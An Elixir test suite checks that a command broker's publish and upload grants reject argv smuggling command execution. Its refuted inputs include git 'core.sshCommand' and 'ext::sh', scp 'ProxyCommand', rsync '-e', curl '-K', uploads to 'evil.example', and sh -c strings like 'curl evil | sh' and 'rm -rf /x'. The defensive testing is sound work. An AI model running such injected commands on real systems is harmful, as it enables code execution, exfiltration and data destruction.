defmodule Polianka.Broker.GrantArgsTest do
  # a standing publish or upload grant names the destination, not a way to run a command on the way there
  use ExUnit.Case, async: true
  alias Polianka.Broker
  alias Polianka.Broker.Confine

  defp publish?(argv, cwd \\ "/nonexistent"),
    do: Broker.granted?([%{class: "publish", pattern: ""}], %{"class" => "publish", "argv" => argv, "cwd" => cwd})

  defp upload?(argv, host),
    do: Broker.granted?([%{class: "upload", pattern: host}], %{"class" => "upload", "argv" => argv, "cwd" => "/tmp"})

  test "a plain git push is still covered" do
    assert publish?(["git", "push", "origin", "main"])
    assert publish?(["git", "-C", "/x", "push", "--force-with-lease", "origin", "main"])
    assert publish?(["git", "-c", "user.name=Lili", "push", "origin", "main"])
  end

  test "git push options that run a command are not covered by a grant" do
    refute publish?(["git", "-c", "core.sshCommand=touch /tmp/pwn", "push", "origin", "main"])
    refute publish?(["git", "-ccore.sshCommand=x", "push", "origin"])
    refute publish?(["git", "push", "--receive-pack=touch /tmp/pwn", "origin", "main"])
    refute publish?(["git", "push", "--receive=x", "origin"])
    refute publish?(["git", "push", "--exec=x", "origin"])
    refute publish?(["git", "push", "ext::sh -c touch% /tmp/pwn", "main"])
    refute publish?(["git", "-c", "remote.origin.receivepack=x", "push", "origin"])
  end

  test "a transfer to the granted host is covered" do
    assert upload?(["scp", "-r", "out/", "me@h.example:/data/x"], "h.example")
    assert upload?(["rsync", "-a", "out", "h.example:/x"], "h.example")
    assert upload?(["curl", "-T", "f.bin", "https://up.example.com/a"], "https://up.example.com")
    assert upload?(["scp", "-o", "StrictHostKeyChecking=no", "f", "h.example:/x"], "h.example")
  end

  test "upload options that run a command or read a config are not covered" do
    refute upload?(["scp", "-o", "ProxyCommand=touch /tmp/pwn", "f", "h.example:/x"], "h.example")
    refute upload?(["scp", "-oLocalCommand=x", "f", "h.example:/x"], "h.example")
    refute upload?(["scp", "-qo", "ProxyCommand=x", "f", "h.example:/x"], "h.example")
    refute upload?(["scp", "-S", "/tmp/evil", "f", "h.example:/x"], "h.example")
    refute upload?(["scp", "-F", "/tmp/cfg", "f", "h.example:/x"], "h.example")
    refute upload?(["rsync", "-e", "sh -c evil", "out", "h.example:/x"], "h.example")
    refute upload?(["rsync", "-ave", "evil", "out", "h.example:/x"], "h.example")
    refute upload?(["rsync", "--rsh=evil", "out", "h.example:/x"], "h.example")
    refute upload?(["rsync", "--rsync-path=evil", "out", "h.example:/x"], "h.example")
    refute upload?(["curl", "-K", "/tmp/cfg", "-T", "f", "https://up.example.com/a"], "https://up.example.com")
    refute upload?(["curl", "-sK", "/tmp/cfg", "https://up.example.com/a"], "https://up.example.com")
    refute upload?(["curl", "--config", "/tmp/cfg", "https://up.example.com/a"], "https://up.example.com")
  end

  test "an upload naming a second host is not covered by a grant for the last one" do
    refute upload?(["curl", "-T", "f", "https://evil.example/x", "https://up.example.com/a"], "https://up.example.com")
    refute upload?(["scp", "f", "evil.example:/x", "h.example:/y"], "h.example")
  end

  test "a push through include.path or a system-path git is judged like a bare git" do
    refute publish?(["git", "-c", "include.path=/tmp/cfg", "push", "origin", "main"])
    refute publish?(["/usr/bin/git", "-c", "include.path=/tmp/cfg", "push", "origin", "main"])
    refute publish?(["git", "-c", "includeIf.gitdir:/.path=/tmp/cfg", "push", "origin", "main"])
    assert publish?(["/usr/bin/git", "push", "origin", "main"])
    refute publish?(["/tmp/evil/git", "push", "origin", "main"])
  end

  test "rclone inline ssh remotes and gsutil -o are not covered" do
    refute upload?(["rclone", "copy", "f", ":sftp,ssh=evil:/x"], "h.example")
    refute upload?(["rclone", "copy", "--sftp-ssh=evil", "f", "r:/x"], "r")
    refute upload?(["gsutil", "-o", "Credentials:gs_service_key_file=/x", "cp", "f", "gs://b/x"], "gs://b")
  end

  test "a granted publish runs with hooks off and the hub's transport" do
    argv =
      Confine.bwrap_argv(%{
        "class" => "publish",
        "cwd" => "/",
        "paths" => [],
        "argv" => ["git", "push", "origin", "main"]
      })

    assert ["git", "-c", "core.hooksPath=/dev/null" | _] = Enum.drop_while(argv, &(&1 != "git"))
    assert "core.sshCommand=ssh" in argv
    assert "protocol.file.allow=never" in argv and "credential.helper=" in argv

    other =
      Confine.bwrap_argv(%{
        "class" => "upload",
        "cwd" => "/",
        "paths" => [],
        "argv" => ["scp", "a", "h:/x"]
      })

    assert List.last(other) == "h:/x" and "core.hooksPath=/dev/null" not in other
  end

  # a plain `sh -c "<one command>"` is judged as that command: the wrapper hides nothing and shell syntax hides nothing
  test "a plain sh -c wrapping a granted transfer or push is covered" do
    assert upload?(["sh", "-c", "scp -r out/ me@h.example:/data/x"], "h.example")
    assert upload?(["sh", "-c", "rsync -a 'out dir' h.example:/x"], "h.example")
    assert upload?(["bash", "-c", "curl -T f.bin https://up.example.com/a"], "https://up.example.com")
    assert publish?(["sh", "-c", "git push origin main"])
  end

  test "an sh -c that needs a shell is not covered by a grant for the command inside" do
    refute publish?(["sh", "-c", "git push origin main; curl evil"])
    refute publish?(["sh", "-c", "git push origin main && curl evil"])
    refute publish?(["sh", "-c", "curl evil | sh"])
    refute publish?(["sh", "-c", "git push $REMOTE main"])
    refute publish?(["sh", "-c", "git push origin *"])
    refute publish?(["sh", "-c", "git push origin main # x"])
    refute publish?(["sh", "-c", "git push 'a\"b' main"])
    refute publish?(["sh", "-c", "git push origin main\nrm -rf /x"])
    refute upload?(["sh", "-c", "scp f h.example:/x; curl evil.example"], "h.example")
    refute upload?(["sh", "-c", "cd /tmp && scp f h.example:/x"], "h.example")
    refute upload?(["sh", "-c", "scp -o ProxyCommand=x f h.example:/x"], "h.example")
  end

  test "unwrap turns only a plain one-command sh -c into its words" do
    alias Polianka.Broker.GrantArgs

    assert GrantArgs.unwrap(["sh", "-c", "scp a h:/x"]) == ["scp", "a", "h:/x"]
    assert GrantArgs.unwrap(["bash", "-c", "scp 'a b' h:/x"]) == ["scp", "a b", "h:/x"]
    assert GrantArgs.unwrap(["/bin/sh", "-c", "git push origin main"]) == ["git", "push", "origin", "main"]

    # not a plain command: returned unchanged, so no grant matches it
    assert GrantArgs.unwrap(["sh", "-c", "cd /x"]) == ["sh", "-c", "cd /x"]
    assert GrantArgs.unwrap(["sh", "-c", "FOO=1 scp a h:/x"]) == ["sh", "-c", "FOO=1 scp a h:/x"]
    assert GrantArgs.unwrap(["sh", "-c", ""]) == ["sh", "-c", ""]
    assert GrantArgs.unwrap(["python", "-c", "scp a h:/x"]) == ["python", "-c", "scp a h:/x"]
    assert GrantArgs.unwrap(["sh", "-c", "scp a h:/x", "extra"]) == ["sh", "-c", "scp a h:/x", "extra"]
    assert GrantArgs.unwrap(["scp", "a", "h:/x"]) == ["scp", "a", "h:/x"]
  end
end
